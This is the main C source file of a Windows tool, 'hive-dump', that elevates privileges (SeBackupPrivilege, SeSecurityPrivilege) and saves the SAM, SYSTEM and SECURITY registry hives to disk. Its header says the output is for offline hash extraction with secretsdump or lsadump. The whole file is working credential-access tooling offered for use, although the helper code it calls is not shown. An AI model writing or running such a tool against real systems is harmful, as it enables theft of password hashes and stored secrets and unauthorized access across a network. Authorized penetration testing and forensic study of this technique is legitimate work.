/*
 * hive-dump — dump SAM, SYSTEM, and SECURITY hives to disk
 * Windows 11 / Server 2025
 *
 * Usage: hive-dump.exe            (dumps to CWD)
 *        hive-dump.exe C:\tmp\    (dumps to specified path)
 *
 * Output files can be used offline with samdump, lsadump, or Impacket secretsdump.
 *
 * Build: Console App, x64, /MT, No precompiled headers
 * Files: main.c  common.h  common.c
 */

#include "common.h"

int main(int argc, char* argv[]) {
    LOG_INFO("hivex - dump SAM + SYSTEM + SECURITY to disk");

    if (argc > 1) {
        if (!SetCurrentDirectoryA(argv[1])) {
            LOG_ERR("SetCurrentDirectory(%s): %lu", argv[1], GetLastError());
            return 1;
        }
    }

    CHAR cwd[MAX_PATH] = { 0 };
    GetCurrentDirectoryA(MAX_PATH, cwd);
    LOG_OK("Output: %s", cwd);
    printf("\n");

    if (!IsElevated()) { LOG_ERR("Run as administrator"); return 1; }
    if (!EnablePrivilege("SeBackupPrivilege"))   return 1;
    if (!EnablePrivilege("SeSecurityPrivilege")) return 1;

    printf("\n");
    if (!DumpAllHives()) return 1;

    printf("\n");
    LOG_INFO("Files written:");
    printf("    %s\n", HIVE_SAM);
    printf("    %s\n", HIVE_SYSTEM);
    printf("    %s\n", HIVE_SECURITY);
    return 0;
}
